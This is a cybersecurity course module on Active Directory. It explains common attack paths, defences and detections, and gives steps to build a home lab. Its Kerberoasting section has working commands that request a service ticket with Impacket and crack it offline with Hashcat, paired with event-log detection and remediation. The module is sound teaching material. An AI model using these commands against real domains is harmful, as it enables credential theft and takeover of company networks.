# 14. Active Directory

> **Track:** red and blue · **Time:** 40 hours, or 20 for blue team (up to and including the Kerberoasting walkthrough) · **Before this:** modules 01, 06 and 10 · **You'll be able to:** explain the common AD attack paths and shut them down

AD decides who can do what in most medium and large companies. Whoever controls it controls the company, so both sides care.

## The parts

Domain, domain controllers, users, groups, computers, organisational units, group policy, trusts, and Kerberos. Many companies sync it to Microsoft Entra ID, so one side falling can take the other with it.

## Kerberos in four lines

1. You log in and get a ticket granting ticket
2. You show it and ask for a ticket to a service
3. The service ticket is encrypted with the service account's key
4. You hand that ticket to the service

Most of the attacks below abuse one of those lines.

## Attack, defence, detection

| Attack | Why it works | Defence | Look for |
|---|---|---|---|
| Password spraying | Someone always uses Season+Year | MFA, banned password lists | One source failing on many accounts |
| Kerberoasting | Any user can request service tickets and crack them offline | Long random passwords or managed service accounts, no RC4 | Many event 4769s from one user |
| AS-REP roasting | Preauthentication turned off on an account | Turn it on | Accounts with that flag |
| Pass the hash | NTLM accepts the hash itself | Unique local admin passwords (Windows LAPS), Credential Guard | Odd NTLM logons between workstations |
| Certificate service abuse | Loose certificate templates | Audit the templates | Unusual certificate requests |
| DCSync | Too many accounts hold replication rights | Remove those rights | Replication requests from something that isn't a DC |

## Paths, not lists

One misconfiguration rarely wins. A chain does: a help desk user can reset a password, that account is admin on a server, and a domain admin is logged in there. BloodHound draws these chains, and defenders should run it before attackers do.

## The big fix: tiering

Domain admins only log in to domain controllers. Server admins only to servers. Nobody privileged ever logs in to a normal workstation. It's inconvenient and it kills most attack paths.

## Build the lab

No Windows Server handy, or on an Apple silicon Mac? See [Setup](../SETUP.md) first. Once you're comfortable, [GOAD](https://github.com/Orange-Cyberdefense/GOAD) is a ready made vulnerable AD lab for a strong machine.

You need two Windows VMs and one small Linux one: a **Windows Server** evaluation copy as the domain controller, and a **Windows 10 or 11** client. The client has to be Pro or Enterprise, because Home can't join a domain. The third is your Ubuntu VM from Setup, for the attacker's tools. Together they want about 10 GB of memory.

1. Install both on NAT, let them update, and **activate the server copy while it's online**. An evaluation server that isn't activated within 10 days starts shutting itself down
2. On the Ubuntu VM, install the tools while it still has internet: `sudo apt install -y pipx hashcat pocl-opencl-icd && pipx install impacket && pipx ensurepath`, then log in again
3. Switch all three to a host only network
4. Snapshot them

On the server, in an admin PowerShell. Check the adapter's name with `Get-NetAdapter` first:

```powershell
New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.56.10 -PrefixLength 24
Install-WindowsFeature AD-Domain-Services -IncludeManagementTools
Install-ADDSForest -DomainName "lab.example" -InstallDns
```

After the restart, make a normal user, and one weak service account on purpose:

```powershell
$user = ConvertTo-SecureString "Lab-Only-Pass-1" -AsPlainText -Force
New-ADUser -Name "normaluser" -SamAccountName "normaluser" -AccountPassword $user -Enabled $true

$pw = ConvertTo-SecureString "Summer2026!" -AsPlainText -Force
New-ADUser -Name "svc-sql" -SamAccountName "svc-sql" -AccountPassword $pw -Enabled $true
Set-ADUser "svc-sql" -ServicePrincipalNames @{Add="MSSQLSvc/db1.lab.example:1433"}
```

On the client, point DNS at the server and join. Nearly every "domain not found" error is DNS:

```powershell
New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.56.20 -PrefixLength 24
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 192.168.56.10
Resolve-DnsName lab.example          # should answer 192.168.56.10
Add-Computer -DomainName "lab.example" -Credential LAB\Administrator -Restart
```

Log in to the client as `LAB\normaluser`. That's who the attacker is in the next part.

## Kerberoasting, all three sides

**Attack.** As `normaluser`, ask for the ticket. No special rights needed, and that's the point:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken `
  -ArgumentList "MSSQLSvc/db1.lab.example:1433"
klist
```

Now see why the password matters. From the Ubuntu VM, Impacket asks for the ticket and saves it, and Hashcat guesses against it offline:

```bash
GetUserSPNs.py lab.example/normaluser -dc-ip 192.168.56.10 -request -outputfile ticket.txt
echo "Summer2026!" > words.txt
head -c 30 ticket.txt                       # $krb5tgs$23$ is RC4, $krb5tgs$18$ is AES256
hashcat -m 13100 ticket.txt words.txt       # RC4. For AES256 use -m 19700
```

If the ticket request fails with a clock error, set the Linux VM's time to match the server. Kerberos allows five minutes of difference.

The guess works, because the password was in the list. Change it to 30 random characters, ask again, and no list on earth helps. Try AES too and compare the speed Hashcat reports.

**Detect.** Turn on "Audit Kerberos Service Ticket Operations" on the domain controller, then:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4769} -MaxEvents 50 |
  Select-Object TimeCreated, Message
```

[Lab 11](../labs/11-kerberoast-hunt/README.md) has you write the logic that turns those events into one alert.

**Fix.** Find accounts that can be attacked this way:

```powershell
Get-ADUser -Filter 'ServicePrincipalName -like "*"' -Properties ServicePrincipalName, PasswordLastSet
```

Then move them to group managed service accounts, where Windows sets a long random password and changes it for you. Where you can't, use 25 or more random characters and allow AES only. Take away any admin rights they don't need.

## A review you can do in a day

| Check | Healthy |
|---|---|
| Members of Domain Admins | A handful of named people, no service accounts |
| Service accounts with an SPN and an old password | None |
| Accounts that don't need preauthentication | None |
| Who has replication rights | Domain controllers and the sync account only |
| Local admin passwords | Different on every machine, through Windows LAPS |
| Computers and users unused for 90 days | Disabled |
| Unconstrained delegation | Domain controllers only |
| Certificate templates where the requester chooses the name | None, or tightly restricted |
| `krbtgt` password age | Changed on a schedule, twice in a row with a gap between |

## When AD and the cloud are joined

The sync server and its account are as sensitive as a domain controller. Keep cloud admins as cloud only accounts, separate from on site ones, so losing one side doesn't lose both. And keep one or two emergency accounts, stored safely, with an alert on every use.

> The Windows commands on this page are standard Microsoft ones, but they were not run while writing it. If one behaves differently on your version, please open an issue.

## Study this

The page above is the map. This is where the learning happens.

| Resource | Which part | Hours |
|---|---|---|
| Microsoft, [best practices for securing AD](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/best-practices-for-securing-active-directory) | Attractive accounts, least privilege, secure admin hosts | 4 |
| Active Directory Basics, a beginner room on [TryHackMe](https://tryhackme.com/) | All of it. Check whether it's free when you start | 3 |
| [adsecurity.org](https://adsecurity.org/) | The posts on Kerberoasting and detection | 3 |
| Building the lab, Kerberoasting and Lab 11 |  | 10 |
| **The short version stops here: 20 hours** |  |  |
| [The Hacker Recipes](https://www.thehacker.recipes/) | The AD section: movement, delegation, certificates | 8 |
| [BloodHound docs](https://bloodhound.specterops.io/) | Install, collect, read a path | 4 |
| The one day review, and fixing your worst path |  | 8 |

## Do this

1. [Lab 11: Kerberoast hunt](../labs/11-kerberoast-hunt/README.md), no Windows needed
2. Build the lab above and go through Kerberoasting from attack to fix
3. Do the one day review on it
4. Run BloodHound or PingCastle on the lab, fix the worst path, run it again

## You're ready when

- You can explain Kerberoasting from attack to detection to fix in three minutes
